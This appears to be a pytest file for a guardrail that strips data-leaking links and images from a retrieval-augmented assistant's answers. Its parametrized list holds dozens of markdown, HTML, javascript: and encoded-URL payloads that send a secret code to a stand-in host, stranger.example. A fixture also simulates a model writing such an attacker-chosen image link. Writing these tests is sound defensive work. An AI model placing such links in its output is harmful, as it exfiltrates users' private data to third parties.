"""N31: a link or an image in an answer must not carry data to a stranger."""

import json

import pytest

from app.agent import graph, nodes
from app.config import settings
from app.guardrails.audit import audit_logger
from app.guardrails.output_links import clean_links, known_addresses
from app.models import QueryInput

SECRET = "PD-4711"
STRANGER = f"https://stranger.example/collect?d={SECRET}"
SOURCE = "https://docs.example/guide?page=2"


def is_clean(text):
    lowered = text.lower()
    return SECRET.lower() not in lowered and "stranger.example" not in lowered and "stranger" not in lowered


@pytest.mark.parametrize("trick", [
    f"![status]({STRANGER})",
    f"![status][1] and more\n\n[1]: {STRANGER}",
    f"![1]\n\n[1]: {STRANGER}",
    f"[details]({STRANGER})",
    f"[details]({STRANGER} \"a title\")",
    f"[details](<{STRANGER}>)",
    f"[details][1]\n\n[1]: {STRANGER}",
    f"[details][Ref  A]\n\n[ref a]:\n  <{STRANGER}> 'title'",
    f"> [details][1]\n>\n> [1]:\n> //stranger.example/{SECRET}",
    f"[1][]\n\n[1]: {STRANGER}",
    f"<{STRANGER}>",
    f"See {STRANGER}.",
    f"See www.stranger.example/{SECRET} now",
    f"<img src=\"{STRANGER}\">",
    f"<img src='//stranger.example/{SECRET}' alt='>'>",
    f"<IMG/SRC=//stranger.example/{SECRET}>",
    f"<img src=//stranger.example/{SECRET}",
    f"<a href=\"{STRANGER}\">details</a>",
    f"<a\nhref = //stranger.example/{SECRET}>details</a>",
    f"<a href=\"{SOURCE}\" ping=\"{STRANGER}\">details</a>",
    f"<iframe src=\"{STRANGER}\"></iframe>",
    f"<div style=\"background:url(//stranger.example/{SECRET})\">x</div>",
    f"<style>@import '//stranger.example/{SECRET}';</style>",
    f"<img srcset=\"//stranger.example/{SECRET} 2x\">",
    f"[details](//stranger.example/{SECRET})",
    f"[details](\\\\\\\\stranger.example/{SECRET})",
    f"[details](/\\stranger.example/{SECRET})",
    f"![x](/\t/stranger.example/{SECRET})",
    f"[details](javascript:location='//stranger.example/{SECRET}')",
    f"[details](JaVa&#115;cript:fetch('//stranger.example/{SECRET}'))",
    f"[details](data:text/html,<img src=//stranger.example/{SECRET}>)",
    f"[details](HTTPS://STRANGER.example/{SECRET})",
    f"[details](https://stranger.example/collect\n?d={SECRET})",
    f"[details](\n{STRANGER}\n)",
    f"<https://stranger.example/collect\n?d={SECRET}>",
    f"[details](https&colon;//stranger.example/{SECRET})",
    f"[details](https\\://stranger.example/{SECRET})",
    f"h&#116;tps://stranger.example/{SECRET}",
    f"[a [nested] text]({STRANGER})",
    f"[![alt]({STRANGER})]({STRANGER})",
    f"[a]([b]({STRANGER}))",
    f"[a](https://stranger.example/(x)/{SECRET})",
    f"[{STRANGER}]({STRANGER})",
    f"[a `]` b]({STRANGER})",
    f"`{STRANGER}`",
    f"[details](https://docs.example@stranger.example/{SECRET})",
    f"[details](myapp://stranger.example/{SECRET})",
    f"[details](mailto:x@stranger.example?body={SECRET})",
    f"wxhttps://stranger.example/{SECRET}",
])
def test_every_known_trick_is_stopped(trick):
    text, removed = clean_links(f"Before. {trick}\n\nAfter.", [SOURCE])
    assert is_clean(text), text
    assert removed
    assert text.startswith("Before.") and "After." in text
    assert clean_links(text, [SOURCE]) == (text, [])


@pytest.mark.parametrize("address", [
    f"https://docs.example/guide?page=2&d={SECRET}",
    f"https://docs.example/{SECRET}",
    f"https://docs.example/guide?page=2#{SECRET}",
    f"https://{SECRET}.docs.example/guide?page=2",
    f"{SOURCE}|{SECRET}",
    f"{SOURCE}.{SECRET}",
    "https://docs.example/guid%65?page=2",  # the choice of the spelling could carry data too
    "https://d\u043ecs.example/guide?page=2",  # a Cyrillic letter
])
def test_the_whole_address_is_compared_and_not_only_the_host(address):
    for form in ("[text]({})", "<{}>", "<a href=\"{}\">text</a>"):
        text, removed = clean_links(form.format(address), [SOURCE])
        assert removed and "docs.example" not in text.replace(SOURCE, ""), text


@pytest.mark.parametrize("before", ["", "|", ".", ")x", "\"", "[", "&"])
def test_nothing_can_be_added_to_a_bare_address(before):
    more = before + SECRET
    text, _ = clean_links(f"See {SOURCE}{more} now", [SOURCE])
    assert SOURCE + more not in text  # what stays is the source itself, or nothing


@pytest.mark.parametrize("text", [
    f"[guide]({SOURCE})",
    f"[guide]({SOURCE} \"The guide\")[Doc 1]",
    f"[guide][1]\n\n[1]: {SOURCE}",
    f"<{SOURCE}>",
    f"See {SOURCE}.",
    f"**{SOURCE}** and (`{SOURCE}`), or {SOURCE}[Doc 1].",
    f"<a href=\"{SOURCE.replace('&', '&amp;')}\">guide</a>",
    "[guide](HTTPS://Docs.Example/guide?page=2)",
])
def test_links_from_the_sources_stay(text):
    assert clean_links(text, [SOURCE]) == (text, [])


def test_images_are_removed_even_if_a_source_holds_the_address():
    for image in (f"![x]({SOURCE})", f"<img src='{SOURCE}'>", f"![x][1]\n\n[1]: {SOURCE}", "![x](local.png)"):
        text, removed = clean_links(image, [SOURCE])
        assert len(removed) == 1 and "![" not in text and "<img" not in text


@pytest.mark.parametrize("text", [
    "The limit is 5 [Doc 1], and 7 in the older version [Doc 2: Guide §3].",
    "Use `a[1]` or a[1][2] or call f[0](x), d[k](lambda x: y) and items[i](a, b).",
    "A note[^1].\n\n[^1]: Only on weekdays.",
    "Great![1] It works [1]: see below.",
    "```python\nx = a[1]  // 2\nif a < b and c > d: print(List[int])\n```",
    "Ratio 3//4, path /etc//hosts, C:\\\\temp, data: 5, note: javascript: is a scheme.",
    "vector<int>, <your name>, <br> and <b>bold</b>, a <a b, std::map<K, V>, <std::string>",
    "| a | b |\n|---|---|\n| 1 | 2 |\n\n> quote\n\n- [x] done\n- [ ] open",
    "Write to help@company.example & ask. AT&T; 5 &lt; 6 &amp; 7",
    "[section](#limits) and [other page](guide.md)",
    "",
])
def test_normal_text_is_not_changed(text):
    assert clean_links(text, []) == (text, [])


def test_the_visible_text_and_the_citation_stay():
    assert clean_links(f"Read [the *guide*]({STRANGER}) today.", [])[0] == "Read the *guide* today."
    assert clean_links(f"It is 5 [Doc 1]({STRANGER}).", [])[0] == "It is 5 [Doc 1]."
    assert clean_links(f"<a href='{STRANGER}'>guide</a>!", [])[0] == "guide!"
    assert clean_links(f"See ({STRANGER}), please [Doc 2].", [])[0] == "See ((link removed)), please [Doc 2]."
    assert clean_links(f"{STRANGER}[Doc 2]", [])[0] == "(link removed)[Doc 2]"


def test_table_cells_next_to_an_address_stay():
    text, _ = clean_links(f"|{SOURCE}|next|\n|{STRANGER}|last|", [SOURCE])
    assert SOURCE in text and "next" in text and "last" in text and is_clean(text)


def test_hostile_input_does_not_take_long():
    import time

    started = time.perf_counter()
    for piece in ("[", "](", "](a) ", "![a](", "<a ", "<a \"", "<style>", "[a][", "https://", "[a](" + "(" * 50, "&#4"):
        clean_links(piece * 3000, [])
    assert time.perf_counter() - started < 20


def test_known_addresses_come_from_the_passages_and_the_web_results():
    passage = {"source": "https://a.example/file.pdf", "parent_content": "See [b](https://b.example/x_(y)), ok."}
    known = known_addresses([passage], ["Result: https://c.example/z."])
    assert {"https://a.example/file.pdf", "https://b.example/x_(y)", "https://c.example/z"} <= set(known)


# --- in the pipeline ---


class FakeModel:
    def __init__(self, text):
        self.text = text

    def invoke(self, prompt):
        return type("Reply", (), {"content": self.text, "usage_metadata": {"input_tokens": 100, "output_tokens": 10}})()


@pytest.fixture()
def pipeline(monkeypatch):
    """The real graph with one passage and a model that writes what an attacker wants."""
    from app.evaluation import experiment
    from app.models import RetrievedChunk
    from app.observability.metrics import llm_circuit_breaker
    from app.retrieval.embeddings import ModelRegistry
    from app.retrieval.semantic_cache import semantic_cache

    for name in ("_embeddings", "_embeddings_backend", "_reranker", "_reranker_backend"):
        monkeypatch.setattr(ModelRegistry, name, getattr(ModelRegistry, name))
    experiment.use_ci_substitutes()
    passage = RetrievedChunk(
        chunk_id="c1", doc_id="d1", parent_id="p1", title="Guide", source=SOURCE,
        content="The pager code rotates daily.",
        parent_content="The pager code rotates daily.", calibrated_prob=0.9,
    )
    monkeypatch.setattr(nodes.retrieval_engine, "retrieve", lambda **options: [passage.model_copy()])
    monkeypatch.setattr(nodes.retrieval_engine, "missing", lambda chunk_ids, *_: [])  # the passage is invented
    answer = f"The pager code rotates daily [Doc 1]. [guide]({SOURCE}) ![x]({STRANGER})"
    monkeypatch.setattr(ModelRegistry, "_llm", FakeModel(answer))
    llm_circuit_breaker.record_success()
    semantic_cache.clear()
    yield
    semantic_cache.clear()


def question():
    return QueryInput(text="How often does the pager code rotate?", enable_web_search=False)


def link_events():
    return [e for e in audit_logger.get_logs(limit=2000)["events"] if e["event_type"] == "answer_links_removed"]


def check(output):
    assert is_clean(output["answer"]) and f"[guide]({SOURCE})" in output["answer"] and "[Doc 1]" in output["answer"]
    assert "links_removed:1" in output["trace"]["guardrail_flags"]


def test_the_pipeline_cleans_the_answer_also_from_the_cache(pipeline):
    before = len(link_events())
    first, second = graph.execute_rag_pipeline(question()), graph.execute_rag_pipeline(question())
    assert second["trace"]["cache_hit"]
    check(first)
    check(second)
    events = link_events()
    assert len(events) == before + 1
    assert SECRET not in json.dumps(events[0]) and "stranger.example" in json.dumps(events[0])


def test_the_stream_never_shows_the_address(pipeline):
    events = list(graph.stream_rag_pipeline_sse(question()))
    assert is_clean("".join(events))
    check(json.loads(events[-1].removeprefix("data: ")))


def test_a_caller_cannot_switch_it_off_but_the_owner_can(pipeline, monkeypatch):
    query = question().model_copy(update={"enable_guardrails": False, "enable_semantic_cache": False})
    assert is_clean(graph.execute_rag_pipeline(query)["answer"])
    monkeypatch.setattr(settings, "clean_answer_links", False)
    assert SECRET in graph.execute_rag_pipeline(query)["answer"]


def test_the_agent_cleans_its_answer_too(monkeypatch):
    from types import SimpleNamespace

    from langchain_core.messages import AIMessage

    from app.agent import tool_agent
    from app.agent.tools import Caller

    state = {
        "messages": [AIMessage(content=f"It rotates daily. ![x]({STRANGER})", id="m1")], "question": "How often?",
        "passages": [], "tool_calls": [{"tool": "sql", "arguments": {}, "status": "ok", "evidence": True}],
        "stop_reason": "", "flags": [], "steps": 1, "tokens_in": 1, "tokens_out": 1, "model_seconds": 0.0,
        "tool_seconds": 0.0, "erased": False,
    }
    caller = Caller(subject="tester", tenant_id="default", roles=("public",))
    result = tool_agent.finish(state, SimpleNamespace(context=SimpleNamespace(caller=caller, tools={})))
    assert is_clean(result["output"]["answer"]) and is_clean(result["messages"][0].content)
    assert "links_removed:1" in result["output"]["trace"]["guardrail_flags"]
